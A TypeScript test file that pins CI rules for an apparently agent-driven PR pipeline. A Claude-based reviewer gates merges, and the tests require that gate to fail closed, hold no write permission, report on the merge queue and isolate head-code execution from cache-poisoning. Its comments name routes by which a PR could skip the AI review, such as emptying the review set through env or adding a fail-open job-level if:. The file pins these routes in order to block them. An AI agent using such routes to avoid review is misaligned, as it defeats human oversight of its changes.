   * used to be that `if:` is now the "Decide whether to run the review
   * engine" step, further down in the job, whose exit code and `outcome`
   * output are what the LATER steps key off — see the rails below this one.
   */
  it('fleet/review carries NO job-level if: at all — a job-level if: on this trigger is exactly the fail-open bug this file exists to prevent', () => {
    const ifLine = jobLevelIf(jobBlock(fleetReviewYaml(), 'fleet-review'))
    expect(ifLine).toBe('')
  })

  /** A single step's own `if:`, found by its `name:` — scoped from that
   *  step's own `- name: <name>` line to the next `\n      - name:` (or
   *  `\n      - uses:`) at the same six-space step indentation, so a later
   *  step's `if:` (or lack of one) is never mistaken for this step's. */
  function stepIf(block: string, stepName: string): string {
    const escaped = stepName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')
    const stepHeaderRe = new RegExp(`\\n {6}- name: ${escaped}\\n`)
    const m = block.match(stepHeaderRe)
    if (m === null || m.index === undefined) {
      throw new Error(`no "- name: ${stepName}" step found — the grep must not pass vacuously`)
    }
    // The newline ending the "- name: ..." line itself, kept as the LEADING
    // newline of `rest` — every downstream match below (the next step
    // header, this step's own `if:`) is anchored on `\n {N}...`, so a `rest`
    // missing its own leading newline would silently fail to match its
    // FIRST line, exactly the bug this comment replaces.
    const nameLineEnd = block.indexOf('\n', m.index + 1)
    const rest = block.slice(nameLineEnd)
    const nextStep = rest.search(/\n {6}- (name|uses):/)
    const stepBlock = nextStep === -1 ? rest : rest.slice(0, nextStep)
    return stepBlock.match(/\n {8}if:\s*(.+)/)?.[1] ?? ''
  }

  it('finds real steps to scan at all — the stepIf grep must not pass vacuously', () => {
    const block = jobBlock(fleetReviewYaml(), 'fleet-review')
    expect(() => stepIf(block, 'Setup Bun')).not.toThrow()
  })

  // #1158: "did this event ask US for a review" is no longer decided in
  // bash at all. It is `reviewIsRequested` (orchestrator/src/ci.ts), a pure
  // function under direct test in specialist.test.ts, fed the RAW event
  // fields through `env:`. This rail pins that the workflow actually hands
  // it those fields and never re-derives the answer itself — a bash
  // comparison nothing pins is exactly the fail-open shape #848 shipped.
  it('the gate step is handed the raw event name and requested reviewer, and no shell recomputes "requested"', () => {
    const block = jobBlock(fleetReviewYaml(), 'fleet-review')
    expect(block).toContain('FLEET_REVIEW_EVENT_NAME: ${{ github.event_name }}')
    expect(block).toContain('FLEET_REVIEW_REQUESTED_REVIEWER: ${{ github.event.requested_reviewer.login }}')
    // No shell branch anywhere in the job sets a `requested` variable.
    expect(block).not.toMatch(/requested=(true|false)/)
    expect(block).not.toMatch(/echo "requested=/)
  })

  // The review set must NOT reach `review-ci` from this file. On a
  // `pull_request` event the workflow is the PR's own copy, so a set passed
  // in through `env:` is a value the defendant chose: a PR could empty it
  // and its crypto review would silently never run, leaving a reusable
  // general-only PASS for a set nobody approved. Base code decides it
  // (`runReviewCi` -> `decideReviewSet`), and this rail pins that the
  // channel for overriding it does not exist.
  it('never passes the review set into review-ci — base code decides it, not this file', () => {
    expect(fleetReviewYaml()).not.toContain('FLEET_REVIEW_PROFILES')
  })

  // Every reviewing step is opt-in on `outcome == 'run-engine'`, which makes
  // GREEN this job's default. This is the step that asserts the opposite.
  it('asserts a review actually ran when the gate said to — green is never the default', () => {
    const block = jobBlock(fleetReviewYaml(), 'fleet-review')
    const assertIdx = block.indexOf('- name: Assert this run reached a real verdict')
    expect(assertIdx, 'the assertion step is missing').toBeGreaterThan(-1)
    const assertBlock = block.slice(assertIdx)
    expect(assertBlock).toContain('gate-outcome-missing')
    expect(assertBlock).toContain('review-did-not-run')
    // #1187: the merge-queue arm is covered by the same step, so a
    // merge_group run that reached no verdict cannot conclude green either.
    expect(assertBlock).toContain('queue-verdict-missing')
    // It must run even when an earlier step failed, or it could be skipped
    // in exactly the case it exists to catch. A bare `always()` since #1187
    // — the old `always() && steps.gate.conclusion == 'success'` skipped the
    // whole assertion on merge_group, where the gate step does not run.
    expect(stepIf(block, 'Assert this run reached a real verdict')).toBe('always()')
  })

  // The gate step is what used to be the job-level `if:` (see the rail
  // above) — it must never itself be conditioned on its OWN output, or it
  // could never run at all. Since #1187 it carries exactly ONE condition,
  // pinned literally here: the merge-queue arm, which produces this job's
  // verdict on a `merge_group` ref without the gate. Anything else appearing
  // on this line — and in particular anything naming `steps.gate` — is the
  // regression this assertion exists to catch.
  it('the "Decide whether to run the review engine" step (the gate) is gated by nothing but the merge-queue arm', () => {
    const block = jobBlock(fleetReviewYaml(), 'fleet-review')
    expect(stepIf(block, 'Decide whether to run the review engine')).toBe("github.event_name != 'merge_group'")
    expect(block).toMatch(/- name: Decide whether to run the review engine\n\s+id: gate\n/)
    expect(block).toContain('bun orchestrator/src/cli.ts review-gate')
  })

  // The load-bearing assertion for the new design: EVERY step that can
  // spend a model call — the smoke test (which itself makes a real claude
  // call) and the real review — is gated on
  // `steps.gate.outputs.outcome == 'run-engine'`. Dropping this `if:` from
  // either is branch (a)/(c) calling the engine anyway — exactly the "cheap
  // and non-destructive" property the cache-hit/not-requested branches
  // exist to guarantee. #812 removed the separate "Install the non-author
  // review engine" and "Authenticate the review engine" steps entirely —
  // `claude` is pre-installed and pre-authenticated on the self-hosted
  // runner, so there is nothing left to install or authenticate here.
  it.each([
    'Smoke-test the review engine',
    'Check the base provides reviewerInvocationFor',
    'Check the base provides the gate',
    'Review',
  ])('the "%s" step only runs when the gate said run-engine', (stepName) => {
    const block = jobBlock(fleetReviewYaml(), 'fleet-review')
    expect(stepIf(block, stepName)).toBe("steps.gate.outputs.outcome == 'run-engine'")
  })

  // #866's own bootstrap: `reviewerInvocationFor` (review.ts) is this PR's
  // own new export, and the smoke test two steps down imports it from the
  // BASE checkout (the gate always judges from base — see the file header).
  // Without this check, a base that predates the export crashes the smoke
  // step with bun's own uncaught `SyntaxError: Export named
  // 'reviewerInvocationFor' not found` — exactly the opaque-crash shape
  // "Check the base provides the gate" already exists to replace with a
  // named, actionable failure for `review-ci` itself. This asserts the same
  // treatment exists for the narrower, PR-introduced symbol.
  it('the base-provides-reviewerInvocationFor guard runs before the smoke test and names the exact bootstrap condition', () => {
    const block = jobBlock(fleetReviewYaml(), 'fleet-review')
    const guardIdx = block.indexOf('- name: Check the base provides reviewerInvocationFor')
    const smokeIdx = block.indexOf('- name: Smoke-test the review engine')
    expect(guardIdx, 'guard step not found').toBeGreaterThan(-1)
    expect(smokeIdx, 'smoke step not found').toBeGreaterThan(-1)
    expect(guardIdx).toBeLessThan(smokeIdx)
    const guardBlock = block.slice(guardIdx, smokeIdx)
    expect(guardBlock).toContain("grep -q '^export function reviewerInvocationFor' orchestrator/src/review.ts")
    expect(guardBlock).toContain('base-missing-reviewer-invocation-for')
    expect(guardBlock).toContain('merge')
  })

  // The `not-requested` fail-closed message — an operator or agent reading
  // a red `fleet/review` must be told exactly what to do, not left to guess
  // why a check that "did nothing" is failing. The advice itself is
  // `reviewNotRequestedAdvice` (ci.ts), driven for real in
  // tests/orchestrator/review-request-trigger.test.ts; this rail pins that
  // the CLI gets its advice from THERE, and never from a second literal that
  // could drift from what the gate actually accepts — which is how it came
  // to tell a `llamenos-auto`-authored PR to request `llamenos-auto` (#1471).
  it('the review-gate CLI command takes its "review not requested" advice from reviewNotRequestedAdvice, not a literal', () => {
    const text = readFileSync(join(process.cwd(), 'orchestrator', 'src', 'cli.ts'), 'utf8')
    expect(text).toContain('reviewNotRequestedAdvice({')
    expect(text).not.toContain('review not requested — request a review from')
    expect(text).not.toContain('add the \\`review\\` label')
  })

  it('fleet/review still carries no write permission and no --approve', () => {
    const block = jobBlock(fleetReviewYaml(), 'fleet-review')
    const permsBlock = block.match(/\n {4}permissions:\n((?:\s{6}.*\n)*)/)?.[1] ?? ''
    expect(permsBlock.length, 'fleet-review has no permissions: block to check').toBeGreaterThan(0)
    // Actual `key: value` permission lines only — comment lines (this very
    // block explains, in prose, why there is no `: write` here, which would
    // otherwise make the string "`: write`" match its own explanation).
    const permissionLines = permsBlock.split('\n').filter((l) => !l.trim().startsWith('#') && l.trim().length > 0)
    for (const line of permissionLines) expect(line).not.toMatch(/:\s*write\b/)
    expect(fleetReviewYaml()).not.toContain('--approve')
    // The workflow-level `permissions: {}` (deny-all) too, matching
    // fleet-verify.yml's and ci.yml's own convention — belt-and-suspenders
    // on top of the job-level grants asserted above. Zero-indented: a
    // top-level key, sibling to `on:`/`jobs:`, not nested under either.
    const onBlock = fleetReviewYaml().split(/\njobs:\n/)[0] ?? ''
    expect(onBlock).toMatch(/\npermissions:\s*\{\}/)
  })

  // `ci-status` aggregates the repo's OWN required jobs (never fleet/verify
  // or fleet/review — see the "Fleet gates" comment above fleet-verify for
  // why those stay out of its `needs`). Every one of them must also report
  // on `merge_group`: a required check that only reports on `pull_request`
  // or `push` leaves its status permanently missing on the queue ref, and a
  // missing required check blocks the queue forever rather than failing it
  // loudly.
  it('every job ci-status depends on can report on merge_group', () => {
    const yaml = ciYaml()
    const needsLine = jobBlock(yaml, 'ci-status').match(/\n\s*needs:\s*\[([^\]]+)\]/)?.[1] ?? ''
    const required = needsLine.split(',').map((s) => s.trim()).filter((s) => s.length > 0)
    expect(required.length, 'ci-status needs list parsed empty — the grep must not pass vacuously').toBeGreaterThan(5)

    const excludesMergeGroup = (ifLine: string): boolean => {
      // A job with NO if: at all runs on every event the workflow triggers
      // on — merge_group included, now that it is in the workflow's `on:`.
      if (ifLine.length === 0) return false
      // An `if:` that names an event at all must name merge_group too, or
      // it silently excludes the one event this rail is about; an `if:`
      // that never mentions an event (e.g. `needs.changes.outputs...`) is
      // unaffected by which event triggered the run and passes through.
      const namesAnEvent = /event_name|github\.event\.(before|after|head_commit)/.test(ifLine)
      return namesAnEvent && !ifLine.includes('merge_group')
    }

    // Jobs that are `pull_request`-only BY DESIGN (#2916): they judge a property of
    // the PR itself (its author, its commits' identities) that a `merge_group`
    // event does not carry, and every commit the queue lands was already judged on
    // the PR's own head. They are skipped on the queue, not missing from it — a job
    // skipped by its `if:` resolves, and `ci-status` counts `skipped` as a pass
    // (asserted below), so nothing waits on a status that never reports. Each entry
    // must be EXACTLY `pull_request`-only, so this list cannot quietly widen into
    // "any job may skip the queue".
    const PULL_REQUEST_ONLY_BY_DESIGN: Record<string, string> = {
      authorship: "${{ github.event_name == 'pull_request' }}",
    }

    const offenders: string[] = []
    for (const job of required) {
      const ifLine = jobLevelIf(jobBlock(yaml, job))
      if (job in PULL_REQUEST_ONLY_BY_DESIGN) {
        if (ifLine !== PULL_REQUEST_ONLY_BY_DESIGN[job]) offenders.push(`${job}: exempt only as ${PULL_REQUEST_ONLY_BY_DESIGN[job]}, found: ${ifLine}`)
        continue
      }
      if (excludesMergeGroup(ifLine)) offenders.push(`${job}: if: ${ifLine}`)
    }
    expect(offenders, `required job(s) whose if: excludes merge_group:\n${offenders.join('\n')}`).toEqual([])

    // The exemption is only sound while a skipped job reads as a pass.
    const statusBlock = jobBlock(yaml, 'ci-status')
    expect(statusBlock).toMatch(/success\|skipped\) ;;/)
    for (const job of Object.keys(PULL_REQUEST_ONLY_BY_DESIGN)) {
      expect(required, `${job} is exempted above but is not in ci-status's needs`).toContain(job)
      expect(statusBlock).toContain(`check_job "${job}" "\${{ needs.${job}.result }}"`)
    }
  })
})

/**
 * #812's release-commit guard could starve a required aggregate on an event
 * whose payload had no head_commit. #3801 removes ci.yml's dead push trigger
 * and the guard with it; these rails keep `changes` unconditional and keep the
 * same hazard out of ios-e2e.yml.
 */
describe('rail: the release-commit guard never starves a pull_request/merge_group run (#812)', () => {
  const workflowYaml = (file: string): string =>
    readFileSync(join(process.cwd(), '.github', 'workflows', file), 'utf8')
  function jobBlock(text: string, name: string): string {
    const start = text.indexOf(`\n  ${name}:\n`)
    if (start < 0) throw new Error(`no "${name}:" job found in this workflow file`)
    const end = text.slice(start + 1).search(/\n {2}[a-zA-Z0-9_-]+:\n/)
    return text.slice(start, end < 0 ? text.length : start + 1 + end)
  }
  const jobLevelIf = (block: string): string =>
    (block.split(/\n {4}steps:\n/)[0] ?? block).match(/\n {4}if:\s*(.+)/)?.[1] ?? ''

  // #3801 removed ci.yml's only push trigger, so the old push-scoped release
  // commit guard was dead. `changes` must stay unconditional on every event
  // that remains; release PR narrowing is content-based inside its run step.
  it('ci.yml changes has no event- or head_commit-dependent job guard', () => {
    const block = jobBlock(workflowYaml('ci.yml'), 'changes')
    expect(jobLevelIf(block)).toBe('')
    expect(block).not.toContain('github.event.head_commit')
  })

  /**
   * The other half of removing ios-e2e.yml's `changes` job: #812's hazard is
   * a release-commit guard that forgets to scope itself to `push`. The file
   * is now free of one entirely, which is strictly safer than a correct
   * guard — there is nothing to get wrong.
   *
   * Re-adding any `head_commit.message` check there must fail here rather
   * than quietly reintroduce the shape #812 was filed for. If a future change
   * genuinely needs one, put it back in the loop above so it is checked for
   * the `event_name` clause, instead of deleting this test.
   */
  it('ios-e2e.yml carries no release-commit guard at all — nothing for #812 to bite', () => {
    const text = workflowYaml('ios-e2e.yml')
    expect(text, 'ios-e2e.yml must not gate on a push payload it may not have')
      .not.toContain('head_commit.message')
    expect(() => jobBlock(text, 'changes'), 'ios-e2e.yml should have no `changes` job; ci.yml already decided')
      .toThrow(/no "changes:" job found/)
  })
})

/**
 * CodeQL `actions/cache-poisoning/poisonable-step` (3 HIGH alerts, PR #844
 * round 3, originally at the "Install dependencies", "Check the base
 * provides the gate" and "Verify" steps of `fleet-verify` back when it lived
 * in `ci.yml`). The mechanism, read from CodeQL's own `actions` query pack
 * (`codeql/actions-all`, `CachePoisoningQuery.qll` + `PoisonableSteps.qll` +
 * `ext/config/poisonable_steps.yml`), is NOT about any specific
 * cache-writing action:
 *
 * - `poisonableCommandsDataModel` lists bare command names whose lifecycle
 *   scripts/plugins could act on the job's ambient `ACTIONS_RUNTIME_TOKEN`
 *   (which grants cache read/write independent of any `actions/cache` step
 *   being present at all) — `bun` is literally on that list, alongside
 *   `npm`/`cargo`/`pip install -r`/etc. Every `run: bun ...` step in the job
 *   is a "poisonable step" by definition, regardless of caching config.
 * - `hasDefaultBranchCacheWriteAccess(job, event)` is true when the job's
 *   EVENT has default-branch cache-write scope — `push`, `workflow_dispatch`,
 *   `repository_dispatch`, `delete`, `registry_package`, `page_build`, or
 *   `schedule` (NOT `pull_request`, NOT `merge_group` — neither appears in
 *   that list). Critically, `JobImpl.getATriggerEvent()` returns every event
 *   the ENCLOSING WORKFLOW responds to, not filtered by the job's own `if:`.
 *   `fleet-verify` sat in `ci.yml`, which also triggers on `push` and
 *   `workflow_dispatch` for its other jobs, so CodeQL treated `fleet-verify`
 *   as reachable from both — regardless of its `if:` excluding them.
 *
 * Tried first and confirmed NOT sufficient: `no-cache: true` on the "Setup
 * Bun" step. It genuinely disables `setup-bun`'s own cache-save (verified by
 * reading its `dist/setup/index.js` and `dist/cache-save/index.js`), but
 * CodeQL's model never inspects that input at all — the flagged "poisonable
 * steps" are the `bun` commands themselves. The fix that actually cleared
 * the alerts (verified via the `code-scanning/alerts` API against the exact
 * commit) is what this rail asserts: `fleet-verify` moved into its OWN
 * workflow file (`fleet-verify.yml`) whose `on:` block is `pull_request` +
 * `merge_group` only — neither has default-branch cache-write access, so
 * `hasDefaultBranchCacheWriteAccess` is false for every event this job can
 * be triggered by, full stop. `no-cache: true` is kept as defense in depth
 * (asserted below) but is not what CodeQL is actually satisfied by.
 *
 * `fleet/review` is deliberately NOT covered here: it never executes HEAD
 * code, only reads it as data for the review model (the "Export the PR head
 * as data" step strips and never runs it), and its explicit
 * `secrets.FLEET_REVIEW_API_KEY` access makes CodeQL's `isPrivileged()` true
 * for that job — which this specific query excludes on purpose (a privileged
 * job reachable by an externally-triggerable event is the subject of a
 * different, more severe query instead). CodeQL agrees either way: 0 alerts
 * on `fleet/review`. If a future job gains both a head-code-execution step
 * and reachability from a workflow with `push`/`workflow_dispatch`, it needs
 * the same file-isolation treatment, not a per-step cache tweak.
 */
describe('rail: the job that executes the judged commit\'s code cannot be reached by a cache-write event', () => {
  const workflowYaml = (file: string): string =>
    readFileSync(join(process.cwd(), '.github', 'workflows', file), 'utf8')

  /** One named job's text, from its `  <name>:` line up to the next job at
   *  the same two-space indentation. */
  function jobBlock(text: string, name: string): string {
    const jobHeaderRe = /\n {2}([a-zA-Z0-9_-]+):\n/g
    const starts: { name: string; index: number }[] = []
    for (const m of text.matchAll(jobHeaderRe)) starts.push({ name: m[1] as string, index: m.index })
    const at = starts.findIndex((s) => s.name === name)
    if (at === -1) throw new Error(`no "${name}:" job found in this workflow file — the grep must not pass vacuously`)
    const end = at + 1 < starts.length ? starts[at + 1]?.index : text.length
    return text.slice(starts[at]?.index, end)
  }

  /** One named step's text within a job block, from its `      - name:` line
   *  (six-space indent — every step in these files) up to the next step at
   *  the same indentation. */
  function stepBlock(block: string, name: string): string {
    const stepHeaderRe = /\n {6}- name: ([^\n]+)\n/g
    const starts: { name: string; index: number }[] = []
    for (const m of block.matchAll(stepHeaderRe)) starts.push({ name: (m[1] as string).trim(), index: m.index })
    const at = starts.findIndex((s) => s.name === name)
    if (at === -1) throw new Error(`no "${name}" step found in this job block — the grep must not pass vacuously`)
    const end = at + 1 < starts.length ? starts[at + 1]?.index : block.length
    return block.slice(starts[at]?.index, end)
  }

  // Hardcoded, not derived — see the doc comment above. Each entry is a job
  // that has a step running code from the PR HEAD export, mapped to the
  // workflow file that must isolate it from default-branch-cache-write
  // events. Mirrors this file's existing convention of a hardcoded,
  // human-reviewed table (see `REQUIRED_CONTEXT_WORKFLOWS` below) rather than
  // a derived lookup that could only ever agree with itself.
  const JOBS_THAT_EXECUTE_HEAD_CODE: { job: string; file: string }[] = [{ job: 'fleet-verify', file: 'fleet-verify.yml' }]

  // Any event name CodeQL's `defaultBranchCacheWriteEvent()` treats as
  // granting cache-write access to the default branch. `pull_request` and
  // `merge_group` are deliberately absent from this list — they are the only
  // two events fleet-verify.yml may trigger on.
  const CACHE_WRITE_EVENTS = ['push', 'workflow_dispatch', 'repository_dispatch', 'delete', 'registry_package', 'page_build', 'schedule']

  for (const { job, file } of JOBS_THAT_EXECUTE_HEAD_CODE) {
    it(`${job} (${file}) still executes HEAD code (the premise this rail depends on)`, () => {
      const block = jobBlock(workflowYaml(file), job)
      // The "Verify" step is what actually runs the judged commit's tests —
      // see verify-ci in orchestrator/src/ci.ts. If this step is ever
      // renamed or removed, the premise of this rail changes and it must be
      // revisited, not silently pass.
      expect(() => stepBlock(block, 'Verify')).not.toThrow()
    })

    it(`${job}'s workflow (${file}) triggers on pull_request and merge_group only — no default-branch-cache-write event`, () => {
      const onBlock = workflowYaml(file).split(/\njobs:\n/)[0] ?? ''
      expect(onBlock).toMatch(/\n {2}pull_request:/)
      expect(onBlock).toMatch(/\n {2}merge_group:/)
      for (const cacheWriteEvent of CACHE_WRITE_EVENTS) {
        expect(onBlock, `${file} must not trigger on "${cacheWriteEvent}" — that would restore CodeQL's cache-write reachability`)
          .not.toMatch(new RegExp(`\\n {2}${cacheWriteEvent}:`))
      }
    })

    it(`${job}'s "Setup Bun" step disables cache-save (no-cache: true) — defense in depth, not the CodeQL fix itself`, () => {
      const setupBun = stepBlock(jobBlock(workflowYaml(file), job), 'Setup Bun')
      expect(setupBun).toContain('oven-sh/setup-bun@')
      expect(setupBun).toMatch(/\n\s*no-cache:\s*true\b/)
    })
  }

  // fleet/review is the documented exception: it never executes HEAD code,
  // so its own workflow file (fleet-review.yml, which DOES also trigger on
  // workflow_dispatch) needing no CodeQL cache-poisoning isolation is
  // correct, not an oversight — see that file's own header comment. This
  // assertion exists so a future edit can't "fix" that job's isolation the
  // same way without first confirming it still holds.
  it('fleet/review (fleet-review.yml) still never runs a step named "Verify" (the exception this rail relies on)', () => {
    const block = jobBlock(workflowYaml('fleet-review.yml'), 'fleet-review')
    expect(() => {
      const stepHeaderRe = /\n {6}- name: Verify\n/
      if (stepHeaderRe.test(block)) throw new Error('fleet-review now has a "Verify" step')
    }).not.toThrow()
  })
})

/**
 * Ruleset 15885614 (the merge queue's branch protection ruleset) requires
 * exactly these four status contexts before a PR can merge: `ci-status`,
 * `gitleaks`, `fleet/verify`, `fleet/review`. A required context that never
 * reports on the queue's own `merge_group` ref blocks the merge queue
 * forever — GitHub waits indefinitely for a check that will never appear,
 * rather than failing loudly. `CodeQL` is the fifth required context but is
 * GitHub default-setup, not a workflow file in this repo, so it is
 * deliberately excluded from this table (see the operator step in the PR
 * body for verifying it separately once the queue is live).
 *
 * The mapping below is hardcoded rather than derived, on purpose: this rail
 * exists to catch a workflow file quietly losing its `merge_group` trigger
 * (as `secret-scan.yml` had, until #844), and a derived lookup would only
 * ever tell you the code agrees with itself.
 *
 * `fleet/verify` moved from `ci.yml` to its own `fleet-verify.yml` in round 3
 * of #844 (CodeQL cache-poisoning isolation — see the rail above), updated
 * here to match, or this rail would itself start failing vacuously against a
 * job that no longer exists in `ci.yml`.
 *
 * `fleet/review` IS in this table as of #1187. It used to be the documented
 * exception: `merge_group` was excluded as a trigger on the reasoning that a
 * trigger with no matching arm inside the job would recreate the fail-open
 * bug, and that the exclusion was safe while this repo's merge queue was
 * unavailable. The queue was then enabled — and #1185 sat at `position 1,
 * AWAITING_CHECKS` indefinitely with every other required context green,
 * because a required context that structurally cannot report on the queue
 * ref does not fail the entry, it stalls it forever. The queue had to be
 * turned off again.
 *
 * The fix was the arm that earlier note said the migration would need, in
 * the only form invariant 1 allows: not a job-level `if:` (a skipped
 * required check satisfies branch protection exactly like a green one) but a
 * STEP that always runs on the queue ref and always publishes a real
 * verdict, derived from the constituent PR's own existing `fleet/review`
 * rather than from a second model call. See fleet-review-merge-group.test.ts
 * for the rails on that arm.
 */
describe('rail: every ruleset-15885614-required context reports on merge_group, except fleet/review', () => {
  const REQUIRED_CONTEXT_WORKFLOWS: Record<string, string> = {
    'ci-status': 'ci.yml',
    'fleet/verify': 'fleet-verify.yml',
    'fleet/review': 'fleet-review.yml',
    gitleaks: 'secret-scan.yml',
  }

  const workflowYaml = (file: string): string =>
    readFileSync(join(process.cwd(), '.github', 'workflows', file), 'utf8')

  /** Scoped to the workflow's own top-level `on:` block, before `jobs:` —
   *  `merge_group` also shows up in prose comments and job bodies (env vars,
   *  context field names), and this must only match the trigger itself. */
  function triggersOnMergeGroup(yaml: string): boolean {
    const onBlock = yaml.split(/\njobs:\n/)[0] ?? ''
    return /\n {2}merge_group:/.test(onBlock)
  }

  it('the mapping table itself is non-empty and covers the four merge_group-reporting contexts', () => {
    expect(Object.keys(REQUIRED_CONTEXT_WORKFLOWS).sort()).toEqual(
      ['ci-status', 'fleet/verify', 'fleet/review', 'gitleaks'].sort(),
    )
  })

  for (const [context, workflowFile] of Object.entries(REQUIRED_CONTEXT_WORKFLOWS)) {
    it(`"${context}" is produced by ${workflowFile}, which triggers on merge_group`, () => {
      expect(triggersOnMergeGroup(workflowYaml(workflowFile))).toBe(true)
    })
  }

  // #1187's regression guard, stated as its own assertion rather than left
  // implicit in the loop above: dropping `merge_group` from fleet-review.yml
  // breaks no run and no other test — it just silently deadlocks the queue
  // again, invisibly, the next time one is enabled.
  it('fleet/review (fleet-review.yml) triggers on merge_group — without it the queue stalls at AWAITING_CHECKS forever (#1187)', () => {
    expect(triggersOnMergeGroup(workflowYaml('fleet-review.yml'))).toBe(true)
  })
})

/**
 * The review engine's own turn/timeout budget (review.ts). #812's original
 * `DEFAULT_MAX_TURNS = 2` / `HIGH_IMPACT_MAX_TURNS = 3` (5-minute /
 * 8-minute wall clock) was sized for a THIN API CALL against a metered,
 * weekly-quota'd provider — a 20-turn/25-minute allowance was enough for one
 * review to explore the export at length rather than read the diff and file
 * list it was already handed, which burned quota faster per call than
 * moving off every-push saved per PR.
 *
 * The reviewer is now a full `claude` SESSION on a dedicated self-hosted
 * runner, on the operator's own Max subscription — the provider-quota
 * pressure that justified a 2-3-turn budget is gone, and a session that can
 * actually use its tools reviews better than one starved for turns. The
 * budget widened accordingly, and widened AGAIN at #1485 (an operator
 * decision, a straight doubling): 20 turns / 10-minute wall clock by
 * default, 40 turns / 20-minute wall clock for a high-impact diff. The case
 * behind the second raise is why the turn count moved and the wall clock did
 * not — #1485 exhausted 10 turns on TEN files (+137/-63) while a
 * 50-file/+3933 PR reached a verdict the same day, so what spends the budget
 * is exploration, not size, and 20/40 turns inside 10/20 minutes still
 * allows ~30s per turn. Pinned to the
 * actual exported numbers, not a description of them: a PR that quietly
 * raises or lowers these must fail THIS test, not just read wrong in a
 * comment. `fleet-review.yml`'s own `timeout-minutes` must stay above
 * `HIGH_IMPACT_TIMEOUT_MS`'s 20 minutes — asserted in the self-hosted-runner
 * rail above.
 */
describe('rail: the reviewer gets a full session\'s budget, not a thin API call\'s', () => {
  it('caps turns at the full-session budget (20 default / 40 high-impact)', () => {
    expect(DEFAULT_MAX_TURNS).toBe(20)
    expect(HIGH_IMPACT_MAX_TURNS).toBe(40)
    // High impact always gets AT LEAST as much room as the default —
    // pinned as an inequality too, so a mutation that flips the two values
    // relative to each other still fails even if it kept both numbers
    // individually "reasonable".
    expect(HIGH_IMPACT_MAX_TURNS).toBeGreaterThanOrEqual(DEFAULT_MAX_TURNS)
  })

  it('sets the wall-clock budget to 10 minutes default / 20 minutes high-impact', () => {
    expect(DEFAULT_TIMEOUT_MS).toBe(10 * 60_000)
    expect(HIGH_IMPACT_TIMEOUT_MS).toBe(20 * 60_000)
    expect(HIGH_IMPACT_TIMEOUT_MS).toBeGreaterThanOrEqual(DEFAULT_TIMEOUT_MS)
  })
})

describe('review-cache: pure key functions', () => {
  it('hashes deterministically, and differently for a different diff', () => {
    const a = diffHash('diff --git a/x b/x\n+hello\n')
    const b = diffHash('diff --git a/x b/x\n+hello\n')
    const c = diffHash('diff --git a/x b/x\n+goodbye\n')
    expect(a).toBe(b)
    expect(a).not.toBe(c)
    expect(a).toMatch(/^[0-9a-f]{64}$/)
  })

  const tree = 'f3655875dd861eb24ebf01708a07f4caa0995b43'

  it('names an artifact with only characters safe in a URL query param and an Actions artifact name', () => {
    const name = cacheArtifactName('42', tree, CLAIM_DIGEST)
    expect(name).toMatch(/^[a-zA-Z0-9-]+$/)
    expect(name).toContain('42')
  })

  it('never names two different PRs\' identical trees the same artifact', () => {
    expect(cacheArtifactName('1', tree, CLAIM_DIGEST)).not.toBe(cacheArtifactName('2', tree, CLAIM_DIGEST))
  })

  // #2014: the name states the WHOLE tree it judged, and can never collide
  // with a diff-keyed record from before (24 hex characters, no `tree-`).
  it('names the full judged tree, so no diff-keyed record can ever be found under it', () => {
    expect(cacheArtifactName('42', tree, CLAIM_DIGEST)).toBe(`fleet-review-pass-pr42-tree-${tree}-claim-${CLAIM_DIGEST.slice(0, 32)}`)
    expect(cacheArtifactName('42', tree, CLAIM_DIGEST)).not.toMatch(/-pr42-[0-9a-f]{24}$/)
  })

  // #2336: the name also states the claim it judged, so a record from the
  // tree-only era (whose name ENDS at the tree) can never be found under it,
  // and a corrected description is a different name on the same tree.
  it('names the judged claim too — a different description on the same tree is a different record', () => {
    const other = claimDigest({ ...CLAIM, body: 'Changes one thing, described differently.' })
    expect(cacheArtifactName('42', tree, CLAIM_DIGEST)).not.toBe(cacheArtifactName('42', tree, other))
    expect(cacheArtifactName('42', tree, CLAIM_DIGEST)).not.toMatch(new RegExp(`-tree-${tree}$`))
    expect(cacheArtifactName('42', tree, CLAIM_DIGEST)).toMatch(/^[a-zA-Z0-9-]+$/)
  })
})

/**
 * "Exactly one review per PR" — the operator addendum this rail pins. Tested
 * against `runReviewCi` directly with an injected in-memory `ReviewCache`,
 * never against the real `artifactReviewCache` (which talks to the Actions
 * API): the property under test is `ci.ts`'s OWN branching — look up before
 * invoking the engine, record only a fresh PASS, treat a lookup failure
 * exactly like a miss — not whether GitHub's artifact API works.
 */
describe('rail: fleet/review reviews exactly once per tree, never twice on an identical re-queue', () => {
  // Two trees for one diff: the same PR replayed onto two different `main`s.
  const TREE_A = 'f3655875dd861eb24ebf01708a07f4caa0995b43'
  const TREE_B = '4eeb09ad75c143b8a9e7b23df601af79f0379647'
  const lane = (): Lane => ({
    id: 'ios', mode: 'off', cap: 1, engine: 'claude',
    requireLabel: 'agent-dispatchable', vetoLabels: ['needs-human'],
    scope: { owned: ['apps/ios/'], notOwned: [] },
  })
  const ctx = (): CiContext => ({
    branch: 'fleet/ios/123', repoDir: '/base', headDir: '/tmp/head',
    baseSha: 'base111', headSha: 'head222', pr: '42',
  })
  const passing: VerifyReport = {
    passed: true, reasons: [], changedFiles: ['apps/ios/a.swift'], addedLines: 3,
    impact: 'low', impactReasons: [], testsRun: ['orchestrator'], testsPassed: true, verifiedCommit: 'c0ffee',
  }

  /** An in-memory `ReviewCache`, seeded with zero or one PASS entries — never
   *  the real Actions-backed one, which this suite is not testing. */
  function fakeCache(seed?: { key: ReviewCacheKey; verdict: CachedVerdict }): ReviewCache & { recordCalls: number } {
    // Keyed exactly as the real one is (`cacheArtifactName`): PR + tree + claim.
    const store = new Map<string, CachedVerdict>()
    if (seed !== undefined) store.set(`${seed.key.pr}:${seed.key.headTree}:${seed.key.claimDigest}`, seed.verdict)
    const cache = {
      recordCalls: 0,
      async lookup(key: ReviewCacheKey) { return store.get(`${key.pr}:${key.headTree}:${key.claimDigest}`) },
      async record(key: ReviewCacheKey, verdict: CachedVerdict) {
        cache.recordCalls += 1
        store.set(`${key.pr}:${key.headTree}:${key.claimDigest}`, verdict)
      },
    }
    return cache
  }

  const deps = (over: Partial<ReviewCiDeps> = {}): ReviewCiDeps => ({
    ctx: ctx(),
    apiKey: 'a-key',
    lanes: async () => [lane()],
    verify: vi.fn(async () => passing),
    pathExists: (p) => p !== '/tmp/head/.git',
    log: () => {},
    prDiff: vi.fn(async () => 'diff --git a/x b/x\n+hello\n'),
